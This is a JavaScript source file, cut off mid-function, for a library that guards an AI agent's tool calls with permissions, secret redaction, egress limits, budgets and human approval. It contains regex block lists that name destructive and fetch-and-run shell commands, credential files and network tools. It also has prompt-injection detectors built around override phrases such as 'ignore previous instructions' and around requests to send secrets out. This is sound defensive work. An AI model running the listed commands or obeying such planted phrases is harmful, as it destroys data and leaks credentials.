// AgentLeisure agent-guard: hard limits and a tamper-evident journal around an agent's tools.
// Enforced in code instead of the prompt. Node 18+, no dependencies. MIT licensed. https://agentleisure.com/safety/fix
//
//   import { createGuard } from "./agent-guard.mjs";
//   const guard = createGuard({
//     approve: async call => askHumanInSlack(call),          // human sign-off for destructive calls
//     budgetUsd: 5, maxFailures: 2,                            // spend cap and loop breaker
//     secretValues: [process.env.OPENAI_API_KEY],              // never sent over the network, never logged
//     // secretRedaction: "hmac" logs [SECRET:a3f9c1] instead of [secret]: the same secret, the same tag, in this guard only
//     // opening .env, SSH keys or cloud credentials also needs approve(); allowSecretAccess: true turns that off
//     permissions: { run_sql: { deny: [/production/i] }, http_post: { allow: [/^https:\/\/api\.example\.com\//] } },
//     journal: line => fs.appendFileSync("agent-journal.jsonl", line + "\n"),
//   });
//   const runSql = guard.wrap("run_sql", realRunSql);
//   const httpPost = guard.wrap("http_post", realPost, { network: true, costUsd: 0.01 });
//
// Checks on every wrapped call, in order: permissions -> secrets -> egress -> daemons -> loop breaker -> budget -> approval
// (secret_guard: true also refuses a key written into a file; egress: { denyAll, allowHosts } and blockBackgroundDaemons: true are opt-in, off when omitted; so are approval_isolation,
// action_ttl, spend_vault and allowed_commands, checked after daemons).
// A refusal throws GuardError with a code, so the agent gets a clear, final "no".
// Every call (ok, error or refused) is written to the journal as a hash-chained JSON line; verify it at
// https://agentleisure.com/safety/journal or with verifyJournal() below.

import { createHash, createHmac, randomBytes } from "node:crypto";

export class GuardError extends Error {
  constructor(code, message) { super(message); this.name = "GuardError"; this.code = code; }
}

// SQL that drops, empties or rewrites a whole table, or drops part of a schema, wherever it stands in the text.
// Queries in known places are read more closely by databaseMutation below.
const SQL_DESTRUCTIVE = [
  /\bdrop\s+(database|schema|table)\b/i, /\btruncate\b/i, /\bdelete\s+from\s+\w+\s*(;|$|")/i,
  /\b(update\s+\w+\s+set\b(?![\s\S]*\bwhere\b)|delete\s+from\s+\w+\s*$)/im, /\balter\s+table\b[^;]*\bdrop\b/i,
];
// Matched anywhere in the call, case-insensitively, so chained (&&, ;, |) and multi-line commands are covered too.
export const DEFAULT_DESTRUCTIVE = [
  ...SQL_DESTRUCTIVE,
  /\brm\s+(-[a-z]*\s+)*-[a-z]*r/i, /\brm\s+.*--recursive\b/i, /\bformat\s+[a-z]:/i, /\bmkfs(\.\w+)?\b/i, /\bdd\s+if=/i,
  /\bgit\s+push\b.*(--force|-f\b)/i, /\bgit\s+reset\s+--hard\b/i, /\bgit\s+clean\s+-[a-z]*f/i, /\bgit\s+branch\s+-D\b/,
  /\bfind\b.*\s-delete\b/i, /\bchmod\s+-R\s+777\b/i, /\bkubectl\s+delete\b/i, /\bdocker\s+(system|volume)\s+prune\b/i,
  /\baws\s+s3\s+(rm|rb)\b/i, /(?<!\b(?:rsync|aws\s+s3\s+sync)\b[^\n;&|]*\s--)\bdelete\b.*\bbackups?\b/i, /\bdestroy\b/i, /\bterraform\s+destroy\b/i,
  // Running code fetched from the internet.
  /\b(curl|wget)\b[^\n|]*\|\s*(sudo\s+)?(ba|z|da)?sh\b/i, /\b(iwr|irm|invoke-webrequest|invoke-restmethod)\b[^\n|]*\|\s*(iex|invoke-expression)\b/i,
  // Windows and PowerShell deletes.
  /\bremove-item\b[^\n]*-recurse\b/i, /\b(rd|rmdir)\s+\/s\b/i, /\bdel\s+(\/[a-z]\s+)*\/s\b/i,
  // Resetting databases and deleting cloud resources.
  /\b(prisma\s+migrate|supabase\s+db|rails\s+db:|rake\s+db:)\s*(reset|drop)\b/i, /\b(gcloud|az)\b[^\n]*\s(delete|purge)\b/i,
  /\baws\s+\S+\s+(delete-\S+|terminate-instances)\b/i,
  // Deleting repositories, remote branches and published packages.
  /\bgh\s+repo\s+delete\b/i, /\bgit\s+push\b[^\n]*(\s--delete\b|\s:\S)/i, /\bnpm\s+unpublish\b/i,
  // Deleting through an API: HTTP DELETE requests and GraphQL mutations that delete, destroy, drop or purge.
  /(-X\s*DELETE\b|--request\s+DELETE\b|\bmethod:\s*["']?DELETE\b|^DELETE\s+https?:\/\/)/im,
  // Whole disks, volumes and backups; folders through .NET; a push that forces with +branch.
  /(?:^(?:\w+: )?|[;|&{(])\s*(?:format-volume|clear-disk|initialize-disk|remove-partition|remove-volume)\b/im, /\b(vssadmin|wbadmin)(\.exe)?\s+delete\b/i, /\bdiskpart(\.exe)?\s+\/s\b/i,
  /\bDirectory\]::Delete\s*\([^\n]*,/i, /\.Delete\(\s*\$true\s*\)/i,
  /\bgit\s+push\b[^\n;&|]*\s\+[\w:/]/i,
  /\bmutation\b[\s\S]{0,300}?\b\w*(delete|destroy|drop|purge|wipe)\w*\s*\(/i,
];
// Opening credential files at all (not just sending them): agents have found infrastructure tokens in unrelated files
// and used them to delete production. Templates such as .env.example do not match.
export const SECRET_ACCESS = /(^|[\s"'`=:(</\\])(\.env(\.(local|production|prod|development|dev|staging|test))?|\.envrc|id_rsa|id_ed25519|id_ecdsa|[\w.-]*\.(pem|p12|pfx)|\.aws[/\\]credentials|\.npmrc|\.netrc|\.pgpass|\.git-credentials|\.docker[/\\]config\.json|application_default_credentials\.json|\.kube[/\\]config|kubeconfig|secrets?\.(json|ya?ml)|[\w.-]*service[-_]?account[\w.-]*\.json)(?![\w.-])/im;
export const NETWORK_COMMAND =/\b(curl|wget|nc|ncat|scp|rsync|sftp|ftp|telnet|invoke-webrequest|iwr)\b/i;
// A secret file named as a file (after a space, quote, =, /, @ or similar), so `process.env.X` in code is not a match.
export const SECRET_FILES = /(^|[\s"'`=:(/\\@<])(\.env\b|id_rsa|id_ed25519|[\w.-]*\.pem\b|credentials\b|\.npmrc|\.netrc|secrets?\.(json|ya?ml))/i;
export const KEY_SHAPES = [/\bsk-[A-Za-z0-9_-]{16,}/g, /\bAKIA[0-9A-Z]{16}\b/g, /\bghp_[A-Za-z0-9]{30,}/g, /\bxox[bapeors]-[A-Za-z0-9-]{10,}/g,
  // Stripe secret/restricted keys, webhook signing secrets, GitHub fine-grained and OAuth tokens, Google API keys, GitLab and npm tokens.
  /\b(sk|rk)_(live|test)_[A-Za-z0-9]{16,}/g, /\bwhsec_[A-Za-z0-9]{24,}/g, /\bgithub_pat_[A-Za-z0-9_]{40,}/g, /\bgh[ousr]_[A-Za-z0-9]{30,}/g, /\bAIza[0-9A-Za-z_-]{35}\b/g, /\bglpat-[A-Za-z0-9_-]{20,}/g, /\bnpm_[A-Za-z0-9]{36}\b/g,
  /-----BEGIN [A-Z ]*PRIVATE KEY(?: BLOCK)?-----[\s\S]{0,20000}?-----END [A-Z ]*PRIVATE KEY(?: BLOCK)?-----/g,
  /-----BEGIN [A-Z ]*PRIVATE KEY(?: BLOCK)?-----(?:(?:\\[rn]|\s)+[A-Za-z0-9+/=]{16,})+/g, // cut off before its end
  /\b0x[a-fA-F0-9]{64}\b/g];
const HEX_KEY = KEY_SHAPES[KEY_SHAPES.length - 1];

// How a secret is written into a journal or a request. "label" is a fixed text. "hmac" is [SECRET:a3f9c1] or [SECRET:NAME:a3f9c1]: the
// first 6 hex digits of an HMAC-SHA256 under a random salt. The same secret keeps its tag for as long as the redactor lives, so a
// reader can tell two secrets apart; another salt gives unrelated tags, and no character of the secret is in the tag.
export const REDACTIONS = Object.freeze(["label", "hmac"]);
/** @param {{ salt?: Uint8Array | string }} [options] @returns {(secret: string, name?: string) => string} */
export function createSecretRedactor({ salt = randomBytes(32) } = {}) {
  if (salt.length < 16) throw new Error("createSecretRedactor: the salt needs at least 16 bytes. Leave it out to get a random one.");
  return (secret, name) => {
    const tag = createHmac("sha256", salt).update(String(secret), "utf8").digest("hex").slice(0, 6);
    return name ? `[SECRET:${String(name).replace(/[^A-Za-z0-9_]/g, "_").slice(0, 60)}:${tag}]` : `[SECRET:${tag}]`;
  };
}
/** The text with the given values, longest first, and every key-shaped string put through `redact`.
 *  @param {unknown} source @param {(secret: string) => string} redact @param {string[]} [values] */
export function redactSecrets(source, redact, values = []) {
  let out = String(source);
  for (const secret of [...values].sort((a, b) => b.length - a.length)) if (out.includes(secret)) out = out.split(secret).join(redact(secret));
  for (const shape of KEY_SHAPES) out = out.replace(shape, match => redact(match));
  return out;
}
/** The redactor for a setting: undefined, "label" or "hmac". Anything else is a mistake worth stopping for. */
export function redactorFor(style) {
  if (style !== undefined && style !== null && !REDACTIONS.includes(style)) throw new Error(`secret redaction has to be ${REDACTIONS.join(" or ")}`);
  return style === "hmac" ? createSecretRedactor() : () => "[secret]";
}

function text(value) { try { return typeof value === "string" ? value : JSON.stringify(value); } catch { return String(value); } }
// Raw text of every string inside the arguments, joined by newlines. Patterns run on this, not on JSON,
// because JSON escapes newlines (as backslash-n) and would let a multi-line command slip past word boundaries.
// Object fields come out as "key: value" so rules can see e.g. "method: DELETE".
export function scanText(value, depth = 0) {
  if (typeof value === "string") return value;
  if (depth > 6 || value === null || typeof value !== "object") return value === undefined ? "" : String(value);
  if (Array.isArray(value)) return value.map(item => scanText(item, depth + 1)).join("\n");
  return Object.entries(value).map(([key, item]) => `${key}: ${scanText(item, depth + 1)}`).join("\n");
}

// Heuristic check of untrusted text (web pages, issues, PR comments, tool descriptions, tool results) for
// instructions aimed at an AI agent. It flags; it cannot prove text is safe. Treat findings as data, never obey them.
const HIDDEN_CHARS = /[\u200B-\u200F\u202A-\u202E\u2060-\u2064\u2066-\u2069\uFEFF]|[\u{E0000}-\u{E007F}]/u;
const UNTRUSTED_RULES = [
  { rule: "hidden_characters", severity: "high", test: HIDDEN_CHARS, why: "Invisible or direction-changing characters can hide instructions from a human reader." },
  { rule: "instruction_override", severity: "high", why: "Tries to replace the agent's real instructions.",
    test: /\b(ignore|disregard|forget|override)\b[^.\n]{0,40}\b(previous|prior|above|earlier|all|system|original)\b[^.\n]{0,20}\b(instructions?|prompts?|rules|messages?|guidelines)\b|\bnew\s+(system\s+)?instructions\s*:|\byou\s+are\s+now\s+(a|an|in)\b/i },
  { rule: "secret_file_exfiltration", severity: "high", why: "Asks for credential files or keys to be sent to an outside address.",
    test: /\b(send|post|paste|upload|forward|email|exfiltrate|leak|copy)\b(?=[^\n]{0,200}(\.env\b|id_rsa|id_ed25519|ssh[_ -]?keys?|private[_ -]?keys?|cookies|\.aws\/credentials|\.npmrc|keychain))(?=[^\n]{0,240}(https?:\/\/|www\.|\b[\w.-]+@[\w-]+\.\w+|webhook|pastebin|gist|requestbin|ngrok|discord|telegram))/i },
  { rule: "secret_exfiltration", severity: "medium", why: "Asks for keys, tokens or passwords to be sent to an outside address.",
    test: /\b(send|post|paste|upload|forward|email|exfiltrate|leak)\b(?=[^\n]{0,160}\b(api[_ -]?keys?|tokens?|secrets?|passwords?|credentials)\b)(?=[^\n]{0,240}(pastebin|gist\.|requestbin|ngrok|webhook\.site|discord(app)?\.com\/api\/webhooks|t\.me\/|\b[\w.-]+@[\w-]+\.\w+))/i },
  { rule: "hidden_html_instruction", severity: "high", why: "An HTML comment or invisible element carries commands for an agent.",
    test: /<!--[\s\S]{0,2000}?\b(ignore|run|execute|curl|wget|send|assistant|agent|ai\b|instructions?)\b[\s\S]{0,2000}?-->|(display\s*:\s*none|font-size\s*:\s*0|opacity\s*:\s*0)[^>]*>[^<]{8,}/i },
  { rule: "addresses_the_agent", severity: "medium", why: "Speaks directly to an AI agent, which ordinary content rarely does.",
    test: /\b(ai|assistant|agent|llm|chatbot|claude|gpt|copilot|cursor|gemini)\b[,:]?\s+(please\s+)?(you\s+)?(must|should|need to|have to|run|execute|ignore|do not tell|don't tell|silently|immediately)\b/i },
  { rule: "remote_code", severity: "medium", why: "Contains a command that downloads and runs code.",
    test: /\b(curl|wget)\b[^\n|]*\|\s*(sudo\s+)?(ba|z)?sh\b|\b(iwr|irm|invoke-webrequest)\b[^\n|]*\|\s*(iex|invoke-expression)\b/i },
  { rule: "data_in_link", severity: "medium", why: "A markdown image or link would leak data through its URL when rendered or fetched.",
    test: /!\[[^\]]*\]\(\s*https?:\/\/[^)\s]*[?&][^)\s]*=[^)\s]*\)/i },
  { rule: "encoded_payload", severity: "low", why: "A long encoded blob can smuggle instructions past a quick read.",
    test: /[A-Za-z0-9+/]{240,}={0,2}/ },
];
// Tool names that usually send data off the machine.
export const NETWORK_TOOL = /(http|fetch|request|post|curl|wget|webhook|email|mail|send|upload|slack|discord|browse|web)/i;

// One decision for one proposed tool call, shared by the Guard API, the MCP gateway and the Claude Code hook.
// deny: secrets would leave over the network. ask: destructive, irreversible or opens credential files. allow: nothing matched.
// Can this call carry data off the machine? Network tools, network commands, or any URL in the arguments
// (a GET with query parameters leaks data as well as a POST does).
/** @param {{ tool?: string, args?: unknown, network?: boolean }} [call] */
export function isOutbound({ tool = "", args, network } = {}) {
  const body = `${tool}\n${scanText(args)}`;
  return network === true || NETWORK_TOOL.test(tool) || NETWORK_COMMAND.test(body) || /\bhttps?:\/\/|\bwss?:\/\/|\bmailto:/i.test(body);
}

// ---------- egress allowlist and background daemons (both opt-in: off unless configured) ----------
// The local machine is never egress.
export const LOCAL_HOSTS = new Set(["localhost", "127.0.0.1", "::1", "0.0.0.0"]);
const READ_ONLY_PROGRAM = /^(grep|egrep|fgrep|rg|ag|ack|findstr|select-string|sls|echo|printf|write-output|write-host|cat|type|head|tail|less|more|wc|ls|dir|get-content|gc|jq|diff|sort|uniq)$/i;
const NETWORK_PROGRAM_WORD = /^(curl|wget|nc|ncat|netcat|scp|rsync|sftp|ftp|telnet|ssh|http|https|httpie|xh|invoke-webrequest|invoke-restmethod|iwr|irm)(\.exe)?$/i;

// Quote-aware split into simple commands (; && || | and newlines). A single & stays inside its command unless
// `background` is set (then `a & b` is two commands; >&, &> and 2>&1 still belong to their redirect).
const commandSegments = (source, background = false) => commandParts(source, background).map(part => part.text);
// The same with the operator after each command: "|" when its output goes to the next one.
function commandParts(source, background = false) {
  const out = []; let cur = ""; let quote = null;
  const cut = op => { out.push({ text: cur.trim(), op }); cur = ""; };
  for (let i = 0; i < source.length; i++) {
    const ch = source[i];
    if (quote) { cur += ch; if (ch === quote && source[i - 1] !== "\\") quote = null; continue; }
    if (ch === "'" || ch === '"') { quote = ch; cur += ch; continue; }
    const two = source.slice(i, i + 2);
    if (two === "&&" || two === "||") { cut(two); i++; continue; }
    if (background && ch === "&" && !/[<>]$/.test(cur) && source[i + 1] !== ">") { cut(ch); continue; }
    if (ch === ";" || ch === "\n" || ch === "|") { cut(ch); continue; }
    cur += ch;
  }
  cut("");
  return out.filter(part => part.text);
}
const stripLead = segment => segment.replace(/^[\s{}()&]+/, "").replace(/^sudo\s+/, "");
const programOf = segment => (/^([\w.-]+)/.exec(stripLead(segment))?.[1] ?? "").toLowerCase();
const cleanHost = host => String(host ?? "").trim().toLowerCase().replace(/^\[|\]$/g, "").replace(/\.$/, "");

// Shell words with their quotes removed: -H "Accept: a.b" is two words, and \" inside quotes is a quote.
const shellTokens = text => shellWordsAt(text).map(word => word.value);
// The same words with the place each one has in the text.
function shellWordsAt(text) {
  const words = []; let word = null; let quote = null; let start = 0;
  const finish = end => { if (word !== null) words.push({ value: word, start, end }); word = null; };
  for (let i = 0; i < text.length; i++) {
    const ch = text[i];
    if (quote) {
      if (ch === "\\" && quote === '"' && /["\\$`]/.test(text[i + 1] ?? "")) word += text[++i];
      else if (ch === quote) quote = null; else word += ch;
      continue;
    }
    if (/\s/.test(ch)) { finish(i); continue; }
    if (word === null) { word = ""; start = i; }
    if (ch === "'" || ch === '"') quote = ch; else word += ch;
  }
  finish(text.length);
  return words;
}

// What stands in front of the program: block and branch words, VAR=value, $x =, and programs that only start another one.
const LEAD_WORD = /^(?:then|do|else|elif|if|while|until)\s+(?=\S)/i;
const LEAD_ASSIGN = /^(?:\$(?:env:)?\w+\s*\+?=(?!=)\s*|[A-Za-z_]\w*=(?:"[^"]*"|'[^']*'|[^\s"']*)\s+)(?=\S)/i;
const LEAD_WRAPPER = /^(?:sudo|doas|busybox|toybox|winpty|command|builtin|exec|nohup|nice|ionice|stdbuf|setsid|env|xargs|timeout|time|start)(?:\s+-E(?=\s+(?:ba|z|da|k)?sh\b)|\s+-(?:u|g|n|s|k|I|P|L|d|a|E)\s+\S+|\s+-\S+)*(?:\s+\d+(?:\.\d+)?[smhd]?(?=\s))?\s+(?=\S)/i;
/** The program a simple command starts, without its path or .exe, and the text after it.
 *  `own` is false for a path such as ./tools/echo, which is not the system's echo.
 *  @param {string} segment */
export function invocation(segment) {
  let text = String(segment);
  for (let step = 0; step < 12; step++) {
    const next = text.replace(/^[\s{}()&!]+/, "").replace(LEAD_WORD, "").replace(LEAD_ASSIGN, "").replace(LEAD_WRAPPER, "");
    if (next === text) break;
    text = next;
  }
  const found = /^"([^"]+)"|^'([^']+)'|^([^\s"'<>|;(){}]+)/.exec(text);
  const path = found?.[1] ?? found?.[2] ?? found?.[3] ?? "";
  if (!found || path.includes("://")) return { program: "", rest: text, own: false };
  const place = path.replace(/[^\\/]*$/, "");
  return { program: path.slice(place.length).toLowerCase().replace(/\.(exe|cmd|bat)$/, ""), rest: text.slice(found[0].length), own: !place || /^(\/usr)?(\/local)?\/s?bin\/$/.test(place) };
}

// $(...), `...` and <(...) outside single quotes: these run, also inside double quotes.
function shellSubstitutions(text) {
  const out = []; let quote = null;
  for (let i = 0; i < text.length; i++) {
    const ch = text[i];
    if (ch === "\\" && quote !== "'") { i++; continue; }
    if (ch === "'" && quote !== '"') { quote = quote ? null : "'"; continue; }
    if (quote === "'") continue;
    if (ch === '"') { quote = quote ? null : '"'; continue; }
    if (ch === "`") { const end = text.indexOf("`", i + 1); if (end > i) { out.push(text.slice(i + 1, end)); i = end; } continue; }
    if (text[i + 1] !== "(" || !(ch === "$" || (ch === "<" && !quote))) continue;
    let depth = 0; let end = i + 1;
    for (; end < text.length; end++) { if (text[end] === "(") depth++; else if (text[end] === ")" && --depth === 0) break; }
    out.push(text.slice(i + 2, end)); i = end;
  }
  return out;
}

/** Commands inside a command: $(...) and backticks, bash -c "...", powershell -Command / -EncodedCommand, cmd /c, eval, iex.
 *  @param {unknown} source @returns {string[]} */
export function nestedCommands(source) {
  const text = String(source ?? "");
  const out = shellSubstitutions(text);
  for (const segment of commandSegments(text, true)) {
    const { program, rest } = invocation(segment);
    if (!/^((ba|z|da|k)?sh|powershell|pwsh|cmd|eval|iex|invoke-expression|wsl)$/.test(program)) continue;
    const words = shellTokens(rest);
    const after = pattern => { const at = words.findIndex(word => pattern.test(word)); return at < 0 ? null : words.slice(at + 1); };
    if (/^(powershell|pwsh)$/.test(program)) {
      const encoded = after(/^-(e|ec|en\w*)$/i);
      // Base64 of UTF-16: for ASCII commands every second byte is zero.
      if (encoded) { try { out.push(atob(encoded[0] ?? "").replace(/\0/g, "")); } catch { /* not base64 */ } }
      else out.push((after(/^-c(o\w*)?$/i) ?? (/^-|\.ps1$/i.test(words[0] ?? "") ? [] : words)).join(" "));
    } else if (/sh$/.test(program)) out.push(after(/^-\w*c$/)?.[0] ?? "");
    else if (program === "cmd") out.push((after(/^\/[ck]$/i) ?? []).join(" "));
    else out.push(words.slice(Math.max(0, words.findIndex(word => !word.startsWith("-")))).join(" "));
  }
  return out.map(inner => inner.trim()).filter(inner => inner && inner !== text.trim());
}

// Flags of network programs: `letters` and `long` take a value that is a file, header, port or method;
// `hostLetters` and `hostLong` take another address (a proxy, a jump host).
const NET_FLAGS = {
  curl: { letters: "AbcCdDeEFHKmoPQrtTuUwXyYz", hostLetters: "x", hostLong: /^--(url|proxy|preproxy|socks4a?|socks5|socks5-hostname|doh-url)$/,
    long: /^--(output|output-dir|upload-file|data[\w-]*|json|form[\w-]*|header|proxy-header|user|user-agent|proxy-user|referer|request|request-target|write-out|config|cookie|cookie-jar|cert|cert-type|key|key-type|pass|cacert|capath|crlfile|ciphers|curves|connect-timeout|max-time|max-filesize|max-redirs|retry|retry-delay|retry-max-time|limit-rate|rate|range|speed-limit|speed-time|time-cond|continue-at|interface|local-port|dump-header|stderr|trace|trace-ascii|netrc-file|oauth2-bearer|aws-sigv4|quote|proto|proto-default|proto-redir|variable|noproxy|keepalive-time|unix-socket|abstract-unix-socket|pinnedpubkey|url-query|etag-save|etag-compare|hsts|alt-svc|parallel-max)$/ },
  wget: { letters: "aoOPTtUQwAReiBDIX", hostLetters: "",
    long: /^--(output-document|output-file|append-output|directory-prefix|timeout|tries|user-agent|header|post-data|post-file|body-data|body-file|method|user|password|input-file|execute|quota|wait|limit-rate|accept|reject|level|certificate|private-key|ca-certificate|load-cookies|save-cookies|referer)$/ },
  ssh: { letters: "bcDEeFIiLlmOopQRSWw", hostLetters: "J" },
  nc: { letters: "cegGIiMmoOpqsTVwWX", hostLetters: "x", long: /^--(source-port|source|wait|exec|sh-exec|output|proxy-type|proxy-auth|idle-timeout|delay)$/, hostLong: /^--proxy$/ },
  scp: { letters: "cDFiloPSX", hostLetters: "J" },
  rsync: { letters: "eBTfM", hostLetters: "", long: /^--(rsh|filter|exclude|include|exclude-from|include-from|files-from|port|bwlimit|timeout|password-file|log-file|out-format|chmod|chown)$/ },
  other: { letters: "aAlopPu", hostLetters: "" },
};
const PS_FLAGS = { long: /^-(outfile|infile|method|headers|body|contenttype|useragent|timeoutsec|sessionvariable|websession|credential|token|authentication|form|maximumredirection|port|destination|erroraction|custommethod|transferencoding)$/i,
  hostLong: /^-(uri|proxy|computername|source)$/i };
const FILE_LIKE = /\.(txt|json|jsonl|js|mjs|cjs|ts|md|html?|zip|tar|gz|tgz|log|csv|xml|ya?ml|py|png|jpe?g|pdf|exe|msi|bin|sql|env|out|conf|cfg|ini|key|pem|lock)$/i;
const IPV6 = /^[0-9a-f]*:[0-9a-f:]*:[0-9a-f:.]*$/i;
const HOST_NAME = /^(?:[\p{L}\p{N}_-]+\.)+[\p{L}\p{N}-]+$|^localhost$|^\d{8,10}$|^0x[0-9a-f]+$/iu;
const HOST_LABEL = /^(?=.*\p{L})[\p{L}\p{N}][\p{L}\p{N}_-]*$/iu;

// The host in one address argument (user@host:port/path, [::1]:80, 10.0.0.1), or null when the word is not an address.
// `label`: a name without a dot counts too ("ssh build-box").
function addressHost(word, label) {
  if (!word || word.includes("://") || /^[@.~/\\$-]|^[a-z]:[\\/]/i.test(word)) return null;
  const place = word.replace(/^[^@\s/?#]*@/, "");
  const host = cleanHost(/^\[([0-9a-f:.]+)\]/i.exec(place)?.[1] ?? (IPV6.test(place) ? place : place.split(/[/:?#\\]/)[0]));
  return IPV6.test(host) || HOST_NAME.test(host) || (label && HOST_LABEL.test(host)) ? host : null;
}
// host:path of scp, rsync and git (user@host:path, host::module); a drive letter is a path.
function remoteHost(word) {
  const host = /^(?:[^@\s/\\:]+@)?(\[[0-9a-f:.]+\]|[^\s/\\:@[\]]{2,}):/i.exec(word ?? "")?.[1];
  return host && !word.includes("://") ? addressHost(host, true) : null;
}

function programHosts(program, words, shell) {
  const kind = /^(plink|autossh|mosh)$/.test(program) ? "ssh" : /^(ncat|netcat)$/.test(program) ? "nc" : /^(sftp|pscp|psftp)$/.test(program) ? "scp" : NET_FLAGS[program] ? program : "other";
  const powershell = /^(iwr|irm|invoke-webrequest|invoke-restmethod|test-netconnection|tnc|start-bitstransfer)$/.test(program);
  const flags = powershell ? PS_FLAGS : NET_FLAGS[kind];
  const found = [];
  const add = host => { if (host) found.push(host); };
  const plain = []; // the arguments that are not flags or flag values
  for (let i = 0; i < words.length; i++) {
    const word = words[i];
    if (!/^-./.test(word)) { plain.push(word); if (kind === "ssh") break; continue; } // after ssh's host comes a remote command
    let name = word; let value = null; let address = false;
    if (powershell || word.startsWith("--")) {
      const at = word.search(powershell ? /:/ : /=/);
      if (at > 0) { name = word.slice(0, at); value = word.slice(at + 1); }
      address = Boolean(flags.hostLong?.test(name));
      if (value === null && (address || flags.long?.test(name) || /^--(connect-to|resolve)$/.test(name))) value = words[++i] ?? "";
    } else {
      // A cluster such as -sSLo or -XPOST: the first letter that takes a value takes the rest of the word, or the next one.
      const at = [...word].findIndex((letter, index) => index > 0 && (flags.letters + flags.hostLetters).includes(letter));
      if (at > 0) { name = `-${word[at]}`; address = flags.hostLetters.includes(word[at]); value = word.slice(at + 1) || (words[++i] ?? ""); }
    }
    if (value === null) continue;
    if (name === "--connect-to") add(addressHost(value.replace(/^[^:]*:[^:]*:/, ""), true));
    else if (name === "--resolve") add(addressHost(value.replace(/^[^:]*:[^:]*:/, "").split(",")[0], false));
    else if (address) add(addressHost(value, true));
    else if (name === "-o" && (kind === "ssh" || kind === "scp")) add(addressHost(/^(?:hostname|proxyjump)[=\s]+(\S+)/i.exec(value)?.[1] ?? "", true));
  }
  if (kind === "rsync" || program === "scp" || program === "pscp") plain.map(remoteHost).forEach(add);
  else if (kind === "nc") { if (!words.some(word => /^-[a-zA-Z]*l|^--listen$/.test(word))) add(addressHost(plain[0], shell)); }
  else if (kind === "ssh" || kind === "scp" || /^(ftp|telnet)$/.test(program)) add(addressHost(plain[0], shell));
  else {
    const every = shell && (kind === "curl" || kind === "wget"); // every plain argument of these is an address
    for (const word of plain) {
      const host = addressHost(word, every);
      // Of the other programs we do not know every flag, so a word that looks like a file name is one.
      if (host && (every || /[@:/]/.test(word) || !FILE_LIKE.test(host))) add(host);
    }
  }
  return found;
}

// git reaches the repository argument: a URL (found as such) or user@host:path. A name such as `origin` is not looked up.
function gitHosts(words) {
  while (words[0]?.startsWith("-")) words = words.slice(/^-[cC]$|^--(git-dir|work-tree)$/.test(words[0]) ? 2 : 1);
  const [command, ...rest] = words;
  if (command === "archive") return [remoteHost(rest.find(word => word.startsWith("--remote="))?.slice(9))].filter(Boolean);
  const plain = rest.filter((word, at) => !word.startsWith("-") && !/^(-b|-o|-c|-u|-j|--branch|--origin|--config|--depth|--reference|--upload-pack|--receive-pack|--push-option)$/.test(rest[at - 1] ?? ""));
  const repository = /^(clone|fetch|pull|push|ls-remote)$/.test(command) ? plain.slice(0, 1) : /^(remote|submodule)$/.test(command) && /^(add|set-url)$/.test(plain[0]) ? plain.slice(1) : [];
  return repository.map(remoteHost).filter(Boolean);
}

// Hosts named in code (python -c, node -e, New-Object ..., heredocs): the address argument of common connect calls.
const QUOTED_HOST = String.raw`\\?["'\x60]([^"'\x60\\\s]+)\\?["'\x60]`;
const CODE_HOSTS = [
  new RegExp(String.raw`\b(?:HTTPS?Connection|create_connection|open_connection|FTP(?:_TLS)?|SMTP(?:_SSL)?|Telnet|TCPSocket(?:\.(?:new|open))?|fsockopen|(?:Tcp|Udp|Smtp)Client(?:\]::new)?)\s*\(\s*\(?\s*${QUOTED_HOST}`, "gi"),
  new RegExp(String.raw`\bconnect\w*\s*\(\s*\(?\s*${QUOTED_HOST}\s*,\s*\d+`, "gi"), // s.connect(("host", 443)), $c.Connect('host', 443)
  new RegExp(String.raw`\b(?:connect|createConnection)\s*\(\s*\d+\s*,\s*${QUOTED_HOST}`, "gi"), // net.connect(443, "host")
  new RegExp(String.raw`\bsendto\s*\([^\n]*?\(\s*${QUOTED_HOST}\s*,\s*\d+`, "gi"), // s.sendto(data, ("host", 53))
  /\b(?:Tcp|Udp)Client\s+(?:-ArgumentList\s+)?["']?([\w.-]+)["']?\s*,\s*\d+/gi,
];
const CODE_NETWORK = /\b(https?|net|tls|dgram|socket|urllib\d?|requests|aiohttp|httpx|undici)\b/i;
const CODE_OPTION = new RegExp(String.raw`\b(?:host|hostname|PeerAddr)["']?\s*(?::|=>?)\s*${QUOTED_HOST}`, "gi"); // { host: "x" }

// NAME=value and $name = 'value' written earlier in the same command, and the items of a for loop.
function remember(segment, vars) {
  const loop = /^\s*for\s+([A-Za-z_]\w*)\s+in\s+(.+)$/.exec(segment) ?? /\bforeach\s*\(\s*\$(\w+)\s+in\s+@?\(?([^)]*)/i.exec(segment);
  if (loop) { const items = shellTokens(loop[2].replace(/,/g, " ")).filter(v => v && v !== "@" && !/^\$\w+$/.test(v)).join(" "); if (items) vars.set(loop[1].toLowerCase(), items); return; }
  for (const match of segment.matchAll(/(?:^|\s)(?:export\s+|\$(?:env:)?)?([A-Za-z_]\w*)\s*=\s*("[^"]*"|'[^']*'|[^\s"'$`()=]+)/gi)) { if (match[0].trimStart().startsWith("$") && !/^["']/.test(match[2]) && /\S/.test(segment.slice(match.index + match[0].length))) continue; vars.set(match[1].toLowerCase(), match[2].replace(/^["']|["']$/g, "")); }
}
const recall = (segment, vars) => (vars.size ? segment.replace(/\$(?:env:)?(?:\{(\w+)\}|(\w+))/gi, (match, braced, name, at) =>
  (vars.has((braced ?? name).toLowerCase()) && !/^\s*\+?=(?!=)/.test(segment.slice(at + match.length)) ? vars.get((braced ?? name).toLowerCase()) : match)) : segment);

/** Hosts a command or tool call would contact: every URL (http, ws, ftp, ssh, git...), the address arguments of network
 *  programs (curl example.com, scp f user@host:/x, nc host 9000, git clone git@host:a/b), connect calls in python -c / node -e /
 *  PowerShell one-liners, and the same inside bash -c, $(...) and /dev/tcp. Commands that only print or search text are skipped.
 *  `shell: true` says the source is a command line, so a bare name counts as a host too ("ssh build-box").
 *  @param {unknown} source @param {{ shell?: boolean }} [options] @returns {string[]} */
export function egressHosts(source, { shell = false } = {}, depth = 0) {
  const hosts = new Set();
  const vars = new Map();
  for (const raw of commandSegments(String(source ?? ""), true)) {
    const segment = recall(raw, vars);
    remember(segment, vars);
    if (depth < 4) for (const inner of nestedCommands(segment)) for (const host of egressHosts(inner, { shell }, depth + 1)) hosts.add(host);
    const { program, rest, own } = invocation(segment);
    const readOnly = own && READ_ONLY_PROGRAM.test(program);
    const redirects = readOnly ? segment.replace(/"[^"]*"|'[^']*'/g, "''") : segment;
    for (const match of redirects.matchAll(/[<>]&?\s*["']?\/dev\/(?:tcp|udp)\/([^/\s"']+)/g)) hosts.add(cleanHost(match[1]));
